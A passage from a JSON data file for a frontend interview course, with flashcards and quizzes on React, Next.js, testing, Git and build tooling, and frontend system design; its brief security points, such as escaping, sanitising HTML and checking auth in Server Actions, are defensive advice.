plugin","eslint-plugin-jsx-a11y"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-security","h":"Security in React apps","cards":[["React auto-escapes…","Text and attribute values."],["Sanitise HTML with","DOMPurify"],["Dangerous URL scheme","javascript:"],["Client bundle secrets","Are public. Keep secrets server-side."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-machine","h":"Machine coding round: approach and practice","cards":[["Machine coding priority","Working core flow first."],["Nested data state options","Nested tree or normalised map."],["Star rating ARIA","radiogroup + radio + aria-checked"],["Always clean up","Timers, listeners, requests."]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-class","h":"Class components and lifecycle methods","cards":[["Class version of React.memo","<code>PureComponent</code>"],["Hook equivalent of an instance field","<code>useRef</code>"],["componentDidMount runs…","Before paint, unlike <code>useEffect</code>"],["Still needs a class","Error boundaries"]],"viz":"classlife","iq":[0,0,0,0,0,0]},{"k":"","id":"re-query","h":"TanStack Query in depth","cards":[["Default staleTime","0, so data is stale immediately"],["First step of an optimistic update","<code>cancelQueries</code>"],["Keep the old page while loading the next","<code>placeholderData: keepPreviousData</code>"],["No data yet vs any request running","<code>isPending</code> vs <code>isFetching</code>"]],"viz":"queryflow","iq":[0,0,0,0,0,0,0]},{"k":"","id":"re-redux","h":"Redux Toolkit in depth","cards":[["Thunk","A function you dispatch, called with <code>dispatch</code> and <code>getState</code>"],["Library behind \"mutations\" in createSlice","Immer"],["Signature of a middleware","<code>store =&gt; next =&gt; action =&gt; …</code>"],["Avoid re-renders from derived arrays","<code>createSelector</code>"]],"viz":"reduxflow","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-router","h":"Routing with React Router","cards":[["Where nested routes render","<code>&lt;Outlet /&gt;</code>"],["Active menu links","<code>NavLink</code>"],["Redirect from a loader","<code>throw redirect('/login')</code>"],["Remix today","React Router's framework mode"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-suspense","h":"Suspense and code splitting in depth","cards":[["Keep old UI while new content loads","<code>startTransition</code>"],["Force a new fallback","Change the <code>key</code>"],["Hide the delay of a lazy chunk","Start the import on hover or focus"],["Loading vs failure","Suspense vs error boundary"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-new","h":"What's new: React 19.2 and 19.3","cards":[["Keep the state of a hidden tab","<code>&lt;Activity mode=\"hidden\"&gt;</code>"],["Label the reason for a transition","<code>addTransitionType('next')</code>"],["Client-only rendering in 19.3","<code>use(browser())</code> inside Suspense"],["Ref to a group without a wrapper","A Fragment ref"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"re-output","h":"Predict the output: React snippets","cards":[["Effects order","Child before parent"],["Updates after await (React 18+)","Batched into one render"],["Reset state in the same position","Give it a different <code>key</code>"],["0 &amp;&amp; &lt;List /&gt; renders","The number 0"]],"react":1,"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"re-solved","h":"Solved machine coding: search, infinite scroll and modal","cards":[["Two parts of a correct live search","Debounce and cancel the old request"],["Trigger for infinite loading","<code>IntersectionObserver</code> on a sentinel element"],["Native modal API","<code>dialog.showModal()</code>"],["Where to put modal padding","On an inner element, so backdrop clicks can be detected"]],"react":1,"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"A parent re-renders. Its child receives the same props and is not memoized. Does the child re-render?","o":["No, props are the same","Yes, children re-render when their parent does","Only if it uses context","Only in Strict Mode"],"a":1,"e":"Without React.memo, a parent render always re-renders its children. Props equality isn’t checked."},{"q":"React.memo(Child) is used, but the parent passes onClick={() => save()}. Result?","o":["Child skips re-render","Child still re-renders because the function is new each time","React throws","The function is cached automatically without the compiler"],"a":1,"e":"A new function reference fails the Object.is check. Wrap it in useCallback, or use the React Compiler."},{"q":"You use array index as key and delete the first item of a list of inputs. What happens to typed text?","o":["It stays with the right item","It shifts to the wrong items","All inputs clear","React throws a key error"],"a":1,"e":"State follows the key. With index keys, every item after the deletion now has the previous item’s key."},{"q":"Which runs before the browser paints?","o":["useEffect","useLayoutEffect","both","neither"],"a":1,"e":"useLayoutEffect runs synchronously after DOM mutation and before paint. useEffect runs after paint."},{"q":"setCount(count + 1) is called three times in one click handler. With count = 0, the next render shows…","o":["3","1","0","2"],"a":1,"e":"All three calls read the same count from the closure. Use setCount(c => c + 1) to get 3."},{"q":"What does \"use client\" at the top of a file do?","o":["Makes only that component render on the client, without SSR","Marks a client boundary: that module and its imports ship to the browser, and are still SSR-rendered","Disables Server Components app-wide","Enables hooks in Server Components"],"a":1,"e":"Client Components are still server-rendered to HTML. The directive decides which code ships as JS and hydrates."},{"q":"Why should you never define a component inside another component's body?","o":["It's a syntax error","It gets a new identity each render, so React remounts it and its state is lost","Hooks stop working","It can't receive props"],"a":1,"e":"A different function reference means a different element type to the reconciler."},{"q":"user.name = \"x\"; setUser(user); What happens?","o":["Re-render with the new name","No re-render, because it's the same object reference","Error thrown","Double render"],"a":1,"e":"Object.is(prev, next) is true. Create a new object instead."},{"q":"An error thrown inside an onClick handler is caught by an error boundary?","o":["Yes","No, boundaries only catch errors during rendering and lifecycles","Only in production","Only with Suspense"],"a":1,"e":"Use try/catch in handlers, or useErrorBoundary from react-error-boundary."},{"q":"Which RTL query should you prefer?","o":["getByTestId","getByRole","container.querySelector","getByClassName"],"a":1,"e":"Role queries mirror how assistive tech and users find elements."},{"q":"Which hook subscribes safely to an external store like Redux or matchMedia?","o":["useEffect + useState","useSyncExternalStore","useMemo","useLayoutEffect"],"a":1,"e":"It prevents tearing in concurrent rendering and supports server snapshots."},{"q":"In the App Router, which file keeps its state across navigations between sibling pages?","o":["template.tsx","layout.tsx","page.tsx","loading.tsx"],"a":1,"e":"Layouts persist; templates remount."},{"q":"Best TypeScript pattern for async UI state?","o":["Separate booleans isLoading, isError, data?","A discriminated union on status","any","An enum of strings plus optional fields"],"a":1,"e":"Each status carries exactly the fields that exist in it, so impossible combinations can't be written."},{"q":"roomId changes. Which runs first?","o":["The new effect","The previous effect’s cleanup","Both together","Neither"],"a":1,"e":"React cleans up the old synchronisation first."},{"q":"Does React.memo prevent re-renders caused by a context change the component reads?","o":["Yes","No"],"a":1,"e":"Context updates bypass memo."},{"q":"In React 19, how does a function component receive a ref?","o":["Only via forwardRef","As a regular ref prop","Via useRef only","It can’t"],"a":1,"e":"ref is now a normal prop."},{"q":"Which update can be interrupted mid-render?","o":["A click handler update","A startTransition update","A flushSync update","A layout effect"],"a":1,"e":"Transitions are low priority and interruptible."},{"q":"Two components call the same custom hook. Their state is…","o":["Shared","Independent","Shared only in Strict Mode","Global"],"a":1,"e":"Hooks share logic, not state."},{"q":"Which is still an XSS risk in React?","o":["{user.name}","<a href={user.url}> without validation","className={user.theme}","key={user.id}"],"a":1,"e":"javascript: URLs execute on click."},{"q":"Which tree does React build during render?","o":["Current","Work-in-progress","Shadow","Static"],"a":1,"e":"It swaps to current on commit."}]},{"id":"nextjs","n":10,"title":"Next.js","meta":"Routing, RSC, Cache Components, actions, security","lead":"The React framework most teams ship, up to date with Next.js 16: routing and layouts, rendering, Server and Client Components, caching with Cache Components, Server Actions, errors, security, testing and upgrades, with a worked build and a case study.","secs":[{"k":"","id":"nx-intro","h":"What Next.js adds to React","cards":[["What does Next.js add to React?","Routing, server rendering, data fetching and caching, a server layer, optimisations."],["App Router default component type","Server Components"],["Pages Router data functions","getServerSideProps, getStaticProps, getStaticPaths"],["When might a Vite SPA be better?","Auth-only, highly interactive apps with no SEO needs."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-routing","h":"Routing, layouts and navigation","cards":[["layout vs template","Layout persists across navigation; template remounts."],["Route group syntax","(folder): organises routes without changing the URL."],["Intercepting route syntax","(.)segment: show a route inside the current layout, as a modal."],["Navigation hooks package","next/navigation"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-rendering","h":"Rendering strategies: static, dynamic, ISR, streaming, PPR","viz":"renderrace","cards":[["SSG vs ISR","SSG: built once. ISR: rebuilt in the background after revalidate or on demand."],["What triggers dynamic rendering?","cookies(), headers(), searchParams, connection(), uncached data."],["Purpose of generateStaticParams","Prebuild dynamic routes at build time."],["What is selective hydration?","Each Suspense boundary hydrates independently as soon as it’s ready."]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"nx-rsc","h":"Server and Client Components in practice","cards":[["RSC vs SSR","RSC: server-only components, no JS shipped. SSR: HTML for first load, code still hydrates."],["Where should \"use client\" go?","On the smallest interactive leaf components."],["How to guard server modules","import \"server-only\""],["Client-visible env var prefix","NEXT_PUBLIC_"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"nx-data","h":"Data fetching patterns","cards":[["Request memoisation","Identical fetches in one render run once."],["Fix sequential awaits","Promise.all, or start promises early and await later."],["Pass data lazily to a client","Pass a promise; read it with use() inside Suspense."],["When to fetch on the client","Interaction-driven, real-time or polling data."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-cache","h":"Caching and revalidation","cards":[["Four Next.js caches","Request memoisation, Data Cache, Full Route Cache, Router Cache."],["Opt a fetch into caching","cache: \"force-cache\" or next: { revalidate, tags }"],["Directive to cache a function","\"use cache\" (with cacheLife and cacheTag)"],["Client-side refresh","router.refresh()"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-actions","h":"Server Actions and mutations","cards":[["What does \"use server\" do?","Marks functions callable from the client as Server Actions."],["Three hooks around actions","useActionState, useFormStatus, useOptimistic"],["Security checklist for actions","Authenticate, authorise, validate, revalidate."],["When to use a route handler instead","Public APIs, webhooks, GET endpoints, streaming."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-handlers","h":"Route handlers and proxy (formerly middleware)","cards":[["Route handler file","route.ts exporting GET, POST, etc."],["Middleware is renamed to…","proxy.ts in Next 16"],["Limit middleware scope with","config.matcher"],["Webhook rule","Verify the signature before trusting the payload."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-auth","h":"Authentication and authorisation","cards":[["Session cookie flags","httpOnly, Secure, SameSite"],["What is a DAL?","A server-only data access layer that checks auth for every read and write."],["Why not auth in layouts only?","Layouts don’t re-run per child navigation; actions bypass them."],["JWT vs DB sessions trade-off","JWT: no lookup, hard to revoke. DB: revocable, needs a lookup."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-perf","h":"Optimisation, metadata and SEO","cards":[["next/image for LCP","preload (or loading=\"eager\" with fetchPriority=\"high\") on the hero image only."],["Per-page dynamic metadata","export async function generateMetadata()"],["next/font CLS fix","Metric-matched fallback fonts with size-adjust."],["Bundle analysis tool","@next/bundle-analyzer"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-deploy","h":"Deployment, runtimes and configuration","cards":[["Slim Docker output","output: \"standalone\""],["Static-only output","output: \"export\""],["Where observability is set up","instrumentation.ts"],["Self-hosted ISR across instances","Configure a shared cache handler, such as Redis."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-pages","h":"Pages Router essentials","cards":[["ISR in the Pages Router","Return revalidate: N from getStaticProps."],["_app vs _document","_app: wraps pages on client and server. _document: server-only HTML shell."],["fallback: true requires","A fallback UI using router.isFallback"],["Where Pages Router props end up","Serialised in __NEXT_DATA__ in the HTML."]],"iq":[0,0,0,0,0]},{"k":"","id":"nx-cc","h":"Cache Components and 'use cache'","cards":[["Turn it on","<code>cacheComponents: true</code>"],["Set how long an entry lives","<code>cacheLife('hours')</code>"],["Make personal data safe to cache","Read it outside and pass it as an argument"],["Guarantee a page stays static","<code>export const ensureStatic = 'navigation'</code>"]],"viz":"cachecomp","iq":[0,0,0,0,0,0,0]},{"k":"","id":"nx-navigation","h":"How navigation, prefetching and the RSC payload work","cards":[["Show pending state inside a Link","<code>useLinkStatus</code>"],["New server data, same client state","<code>router.refresh()</code>"],["Change the URL without asking the server","<code>window.history.replaceState</code>"],["Biggest cause of a large RSC payload","Too much data in Client Component props"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-errors","h":"Error handling in the App Router","cards":[["Validation errors in an action","Return them, don't throw"],["Error in the root layout","<code>global-error.tsx</code>"],["Find the real error in production","Match the <code>digest</code> in the server logs"],["Report all server errors","<code>onRequestError</code> in <code>instrumentation.ts</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-security","h":"Security in Next.js apps","cards":[["Make a module server-only","<code>import 'server-only'</code>"],["Server Action behind a proxy domain","<code>serverActions.allowedOrigins</code>"],["Cost of a CSP nonce","Pages must render per request"],["Three checks in every action","Session, permission, input"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-upgrade","h":"Next.js versions: what changed from 13 to 16","cards":[["First version with async params","15, and required in 16"],["Single-argument revalidateTag in 16","Deprecated: pass a profile such as <code>'max'</code>"],["Default bundler since 16","Turbopack"],["Run the official codemods","<code>npx @next/codemod@latest upgrade</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-testing","h":"Testing and debugging Next.js apps","cards":[["Log server fetches and cache hits","<code>logging.fetches</code> in <code>next.config</code>"],["Mock redirect correctly","Make it throw, like the real one"],["High time to first byte","Something is awaited before the first Suspense boundary"],["Run end-to-end tests against","<code>next build &amp;&amp; next start</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-build","h":"Build it: a product list with search, filters and pagination","cards":[["Source of truth for filters","The URL"],["Update the URL while typing","Debounced <code>router.replace</code>"],["Pagination controls should be","Links"],["Price in a cart action comes from","The database, never the form"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nx-case","h":"Case study: choosing rendering for an online shop","cards":[["Refresh one product everywhere","A tag per product, such as <code>product-42</code>"],["Price at checkout","Read again on the server"],["Optional content that may fail","Its own Suspense and error boundary"],["Unknown product","<code>notFound()</code>, which adds <code>noindex</code> if the shell was already sent"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"In the App Router, what makes a route dynamic?","o":["Using Link","Reading cookies() or headers()","Using next/image","Having a layout"],"a":1,"e":"Request-time APIs opt the route into per-request rendering."},{"q":"From Next 15, fetch in a Server Component is…","o":["Cached forever","Uncached unless you opt in","Cached for 60s","Only cached in production"],"a":1,"e":"Opt in with cache: \"force-cache\", revalidate or \"use cache\"."},{"q":"A Client Component needs to show server-rendered content. How?","o":["Import the Server Component","Receive it as children from a Server Component","Fetch HTML in useEffect","Use getServerSideProps"],"a":1,"e":"Composition via props crosses the boundary."},{"q":"Which is true about Server Actions?","o":["They’re private functions","They’re POST endpoints that must check auth themselves","They only work with JavaScript enabled","They’re for fetching data"],"a":1,"e":"Every action is publicly callable; authenticate and authorise inside."},{"q":"layout.tsx vs template.tsx: which remounts on navigation?","o":["layout","template","both","neither"],"a":1,"e":"Templates create a new instance per navigation."},{"q":"ISR with revalidate 60: the first request after expiry gets…","o":["A fresh render","The stale page while regeneration runs in the background","An error","A 304"],"a":1,"e":"Stale-while-revalidate semantics."},{"q":"Where should \"can this user delete this invoice?\" be enforced?","o":["The proxy only","The data access layer or the action that deletes","The UI","next.config"],"a":1,"e":"Authorisation belongs next to the data operation."},{"q":"Which runtime supports all npm packages and Node APIs?","o":["Edge","Node.js","Browser","Both equally"],"a":1,"e":"Edge supported a Web API subset only, and is now deprecated."},{"q":"next/image with fill and no sizes will likely…","o":["Download too-large images","Fail to render","Load AVIF only","Disable lazy loading"],"a":0,"e":"Without sizes, the browser assumes 100vw."},{"q":"getStaticPaths fallback: false returns what for an unlisted path?","o":["SSR","A fallback UI","404","The home page"],"a":2,"e":"Only prebuilt paths exist."}]},{"n":11,"secs":[{"k":"","id":"te-strategy","h":"What to test, and at which level","cards":[["Base of the testing trophy","Static analysis: types and linting"],["Where most frontend bugs live","Between units, so integration tests pay off"],["Two marks of a good test","Fails when behaviour breaks, survives refactoring"],["Coverage is good for…","Finding untested areas, not proving quality"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-unit","h":"Unit tests with Vitest and Jest","cards":[["Deep equality that notices undefined keys","<code>toStrictEqual</code>"],["Table-driven tests","<code>it.each([...])</code>"],["Testing that a function throws","<code>expect(() =&gt; fn()).toThrow()</code>"],["Three parts of a test","Arrange, act, assert"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"te-doubles","h":"Mocks, stubs, spies and fake timers","cards":[["Spy","Records how something was called"],["Fake","A simplified working implementation"],["Advance timers with promises","<code>advanceTimersByTimeAsync</code>"],["Where to mock","At the edges of your system"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"te-network","h":"Testing async code and the network with MSW","cards":[["Override one handler in a test","<code>server.use(…)</code>"],["Wait for an element to appear","<code>await screen.findBy…</code>"],["Simulate a network failure in MSW","<code>HttpResponse.error()</code>"],["TanStack Query in tests","New QueryClient per test, <code>retry: false</code>"]],"viz":"mswflow","iq":[0,0,0,0,0,0]},{"k":"","id":"te-component","h":"Component tests that survive refactoring","cards":[["First-choice query","<code>getByRole</code> with a name"],["Checking absence","<code>queryBy…</code> with <code>not.toBeInTheDocument()</code>"],["jsdom's biggest limitation","No layout"],["Realistic typing and clicking","<code>@testing-library/user-event</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-e2e","h":"End-to-end tests with Playwright","cards":[["Why locators don't go stale","They're resolved again for each action"],["Save login state","<code>context.storageState({ path })</code>"],["Main cause of flaky E2E tests","Fixed waits and shared data"],["Best tool for a CI-only failure","The Playwright trace"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-visual","h":"Visual regression and accessibility testing","cards":[["Playwright screenshot assertion","<code>toHaveScreenshot()</code>"],["Best place to generate baselines","The same container image as CI"],["Scan again with axe after…","Opening menus and dialogs"],["Manual accessibility minimum","Keyboard only, screen reader, zoom, reduced motion"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-practice","h":"Test suites in practice: flakiness, TDD and contracts","cards":[["Red, green, refactor","The TDD cycle"],["Consumer-driven contracts","The frontend records what it needs and the backend verifies it"],["First step with a flaky suite","Measure, then quarantine with an owner"],["Tests your tests","Mutation testing (Stryker)"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"Which failure is an end-to-end test best at finding?","o":["A rounding error","The login page can't reach the real API","A typo in a type","A missing key"],"a":1,"e":"Only E2E runs the deployed parts together."},{"q":"Which query should you try first in Testing Library?","o":["getByTestId","querySelector","getByRole","getByText"],"a":2,"e":"It matches how users and assistive technology find elements."},{"q":"getByText throws, but the text appears after a fetch. Use…","o":["queryByText","findByText","a longer timeout in getBy","setTimeout"],"a":1,"e":"findBy waits for the element."},{"q":"Best way to test a 5-second polling interval?","o":["Wait 5 seconds","Change the code to 5 ms","Fake timers","Skip it"],"a":2,"e":"Advance the clock instantly and deterministically."},{"q":"A test passes alone but fails in the full suite. The likely cause?","o":["Slow CPU","State shared between tests","A wrong matcher","Too many assertions"],"a":1,"e":"Something leaks from another test."},{"q":"Why build visual baselines in CI's container?","o":["It's cheaper","Fonts and rendering differ between systems","Git needs it","To skip reviews"],"a":1,"e":"The same environment gives the same pixels."},{"q":"What's wrong with waitForTimeout(2000)?","o":["It's deprecated in CSS","It's either too short or too long","It only works in Chrome","Nothing"],"a":1,"e":"Wait for a condition instead."},{"q":"You fix a production bug. What should come with it?","o":["A snapshot","A test that failed before the fix","Higher coverage targets","A retry"],"a":1,"e":"It proves the fix and stops the bug coming back."},{"q":"Which double is an in-memory database?","o":["Spy","Stub","Fake","Dummy"],"a":2,"e":"It's a working, simplified version."},{"q":"axe reports no violations. The page is…","o":["Fully accessible","Free of detectable rule violations only","Ready for certification","Inaccessible"],"a":1,"e":"Manual checks are still needed."}],"id":"testing","title":"Testing","meta":"Strategy, Vitest, MSW, Playwright, a11y","lead":"How to test frontend code with confidence: choosing what to test, unit and component tests, mocking, the network, end-to-end tests, visual and accessibility checks, and keeping a suite fast and trusted."},{"n":12,"secs":[{"k":"","id":"to-git","h":"How Git works: commits, branches, merge and rebase","cards":[["A Git branch is…","A movable pointer to a commit"],["Safe force push","<code>git push --force-with-lease</code>"],["Stage only parts of a file","<code>git add -p</code>"],["Golden rule of rebasing","Don't rebase commits other people have built on"]],"viz":"gitgraph","iq":[0,0,0,0,0,0]},{"k":"","id":"to-gitteam","h":"Git in a team: undoing, conflicts and reviews","cards":[["Undo the last local commit but keep the changes","<code>git reset --soft HEAD~1</code>"],["Binary search for a bad commit","<code>git bisect</code>"],["Record of where HEAD has been","<code>git reflog</code>"],["Trunk-based development needs…","Strong CI and feature flags"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"to-npm","h":"npm, versions and lockfiles","cards":[["Install exactly what's in the lockfile","<code>npm ci</code>"],["Why is this package installed?","<code>npm explain &lt;name&gt;</code>"],["Phantom dependency","One you import without declaring it"],["Peer dependency","The host app must provide it"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"to-bundlers","h":"How bundlers work","cards":[["Stages of a bundler","Resolve, transform, build graph, tree-shake, split, minify"],["Vite 8's bundler","Rolldown, written in Rust"],["File name with a hash","Enables long-term caching"],["webpack loader vs plugin","Transforms one file type, or hooks into the whole build"]],"viz":"bundler","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"to-transpile","h":"Transpiling, polyfills and source maps","cards":[["Optional chaining in an old browser","Transpile it"],["Promise.any in an old browser","Polyfill it"],["Three steps of a transpiler","Parse, transform, generate"],["Baseline widely available","30 months after it works in all major engines"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"to-lint","h":"Linting, formatting and Git hooks","cards":[["Turn off ESLint rules that clash with Prettier","<code>eslint-config-prettier</code>"],["Run tools on staged files only","<code>lint-staged</code>"],["ESLint's current config file","<code>eslint.config.js</code> (flat config)"],["Keep git blame useful after reformatting","<code>.git-blame-ignore-revs</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"to-cicd","h":"CI/CD pipelines for frontend","cards":[["Build once, promote everywhere","Release exactly the files you tested"],["Chunk load errors after a release","Old chunks were deleted while tabs were still open"],["Continuous delivery vs deployment","Manual release button, or automatic release"],["Safest way for CI to log in to a cloud","Short-lived OIDC credentials"]],"viz":"pipeline","iq":[0,0,0,0,0,0]},{"k":"","id":"to-release","h":"Releases, feature flags and production monitoring","cards":[["Canary release","A small share of traffic gets the new version first"],["Send data while the page closes","<code>navigator.sendBeacon</code>"],["Percentile to use for web vitals","The 75th"],["Every feature flag needs…","An owner and a removal date"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does git rebase do to your commits?","o":["Deletes them","Merges them into one","Recreates them on a new base","Moves them without changing ids"],"a":2,"e":"New parents mean new commit ids."},{"q":"Safest way to undo a commit that others have pulled?","o":["reset --hard","revert","amend","push --force"],"a":1,"e":"Revert adds a new commit."},{"q":"Which command fails if package.json and the lockfile disagree?","o":["npm install","npm ci","npm update","npm audit"],"a":1,"e":"It installs exactly what's in the lockfile."},{"q":"A UI library should list React under…","o":["dependencies","devDependencies","peerDependencies","bundledDependencies"],"a":2,"e":"The app then provides a single copy."},{"q":"Tree shaking relies on…","o":["CommonJS","Static ES module imports","Source maps","Minification"],"a":1,"e":"Static structure shows what's unused."},{"q":"Optional chaining fails in an old browser. You need to…","o":["Polyfill it","Transpile it","Add a source map","Use a CDN"],"a":1,"e":"It's syntax, not a missing function."},{"q":"Who enforces lint rules for certain?","o":["The editor","Pre-commit hooks","Required CI checks","Prettier"],"a":2,"e":"The others can be skipped."},{"q":"After each release some users see \"Failed to fetch dynamically imported module\". Fix?","o":["Disable code splitting","Keep old chunks available for a while","Cache index.html longer","Remove hashes"],"a":1,"e":"Open tabs still ask for the previous files."},{"q":"Which variable is safe to expose in a frontend bundle?","o":["A database password","A payment secret key","A publishable key restricted by domain","A signing secret"],"a":2,"e":"Anything in the bundle is public."},{"q":"Errors jump just after a 5% canary. First step?","o":["Continue to 50%","Send traffic back to the old version","Add more logging","Wait a day"],"a":1,"e":"Limit the damage, then investigate."}],"id":"tooling","title":"Tooling and Workflow","meta":"Git, npm, bundlers, linting, CI/CD","lead":"The tools around the code: how Git really works, dependencies and lockfiles, bundlers, transpiling and polyfills, linting, CI/CD pipelines, releases and production monitoring."},{"id":"sysdesign","n":13,"title":"Frontend System Design","meta":"RADIO, architecture, APIs, case studies","lead":"How to answer frontend system design rounds: the RADIO framework, requirements, client architecture, API and data design, performance at scale, four classic case studies, cross-cutting concerns and scaling teams.","secs":[{"k":"","id":"sd-intro","h":"The frontend system design interview","viz":"radio","cards":[["RADIO","Requirements, Architecture, Data model, Interface, Optimisations"],["Component vs product questions","Component: API, a11y, states. Product: architecture, data flow, rendering."],["First thing to do","Clarify requirements and state assumptions."],["What gets graded","Structure, trade-offs, frontend depth, communication."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-req","h":"Requirements, scope and estimation","cards":[["Three requirement lists","Functional, non-functional, out of scope."],["Key frontend non-functionals","Performance, a11y, i18n, offline, SEO, security."],["Typeahead request-rate fix","Debounce plus cache."],["DOM size rule of thumb","Thousands of nodes per list: virtualise."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-arch","h":"Client architecture","viz":"clientarch","cards":[["Five kinds of client state","Server cache, URL, local UI, global client, form."],["Why an API client layer?","Auth, retries, errors, dedupe and typing in one place."],["Feature-based folders","Group components, hooks, API calls and tests by feature."],["SEO + mostly static page","SSG or ISR"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-api","h":"API design from the client’s side","cards":[["Cursor vs offset","Cursor: stable and fast for live lists. Offset: page numbers, unstable when data changes."],["When to use SSE","One-way server push: notifications, scores, AI streams."],["Purpose of idempotency keys","Make retries safe from duplicates."],["What is a BFF?","A frontend-owned API layer shaped for each client."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-state","h":"Data model, normalisation and sync","cards":[["Normalised store shape","Entities by id; lists hold ids."],["Optimistic update steps","Snapshot, apply, send, roll back on error, reconcile."],["Cross-tab sync tool","BroadcastChannel"],["Derived data rule","Compute during render; don’t store it."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-perf","h":"Performance at scale","cards":[["Good CWV thresholds","LCP ≤ 2.5s, INP ≤ 200ms, CLS ≤ 0.1 (p75)"],["10k-row list solution","Virtualisation plus pagination."],["Budget enforcement tools","size-limit, Lighthouse CI, RUM alerts"],["Lab vs field","Lab for debugging; field for truth."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-feed","h":"Case study: news feed with infinite scroll","cards":[["Feed pagination type","Cursor"],["New posts UX","A banner; prepend on click."],["Feed ARIA role","role=\"feed\" with article items"],["Image CLS prevention in feeds","Width and height from the API."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-auto","h":"Case study: autocomplete / typeahead","cards":[["Autocomplete pipeline","Debounce, cache, abort, fetch, render."],["Combobox key attribute","aria-activedescendant"],["Cache type for queries","LRU with optional TTL."],["IME handling","Wait for compositionend before querying."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-chat","h":"Case study: chat and messaging","cards":[["Prevent duplicate sends","Client-generated UUID as an idempotency key."],["Detect dead sockets","Heartbeat ping/pong with timeout."],["History pagination direction","Backwards with a cursor; preserve scroll."],["Mark as read when…","Messages are visible and the tab is focused."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-grid","h":"Case study: large data grid and dashboard","cards":[["Server-side row model","The grid fetches blocks of rows as you scroll."],["Grid a11y attributes","role=\"grid\", aria-rowcount, aria-rowindex, aria-sort"],["Live update strategy","Buffer and apply per frame, keyed by row id."],["Where to compute aggregates on big data","Server or a Web Worker."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-cross","h":"Cross-cutting concerns","cards":[["i18n message format","ICU (plural, select)"],["RTL CSS technique","Logical properties (margin-inline-start) plus dir=\"rtl\""],["Safe rollout tools","Feature flags, canaries, kill switches"],["Frontend observability basics","Error tracking, RUM vitals, logs, session replay."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-scale","h":"Scaling frontend teams: micro-frontends, monorepos, design systems","cards":[["Module Federation shares React as…","A singleton"],["Simplest micro-frontend split","By route, behind a proxy."],["Monorepo tools","Turborepo, Nx, pnpm workspaces"],["Design system layers","Tokens, primitives, patterns, docs, governance."]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does the O in RADIO stand for?","o":["Observability","Optimisations and deep dives","Offline","Ownership"],"a":1,"e":"Requirements, Architecture, Data model, Interface, Optimisations."},{"q":"Best pagination for a live chat history?","o":["Offset","Cursor","Page numbers","Random access"],"a":1,"e":"Cursor pagination is stable with inserts."},{"q":"Where should focus stay in an autocomplete while navigating options?","o":["On each option","In the input with aria-activedescendant","On the listbox","On the document"],"a":1,"e":"The combobox pattern keeps focus in the input."},{"q":"Messages should be ordered by…","o":["Client clock","Server sequence number","Arrival order in the socket only","Message id string"],"a":1,"e":"Server sequence is authoritative."},{"q":"Main reason to choose micro-frontends?","o":["Better performance","Independent deploys for many teams","Easier state sharing","SEO"],"a":1,"e":"They solve organisational scaling problems."},{"q":"New posts arrive while reading a feed. Best UX?","o":["Insert above immediately","Show a \"N new posts\" banner","Reload","Hide them"],"a":1,"e":"Avoid scroll jumps; let the user opt in."},{"q":"Filters on a dashboard should be stored in…","o":["Local state","The URL","A cookie","sessionStorage only"],"a":1,"e":"URL state is shareable and survives reloads."},{"q":"High-frequency grid updates should be…","o":["Applied per message","Batched per animation frame by row id","Ignored","Polled"],"a":1,"e":"Batching bounds render work."},{"q":"Which is a non-functional requirement?","o":["Users can like posts","LCP under 2.5s on mid-range Android","Users can comment","Posts show images"],"a":1,"e":"Performance targets are non-functional."},{"q":"Correct handling for plurals across languages?","o":["String concatenation","ICU plural messages","if n === 1","CSS content"],"a":1,"e":"ICU handles each language’s plural rules."}]},{"n":14,"secs":[{"k":"","id":"ir-complexity","h":"Big-O for frontend engineers","cards":[["Cost of <code>array.includes</code>","O(n)"],["Fix 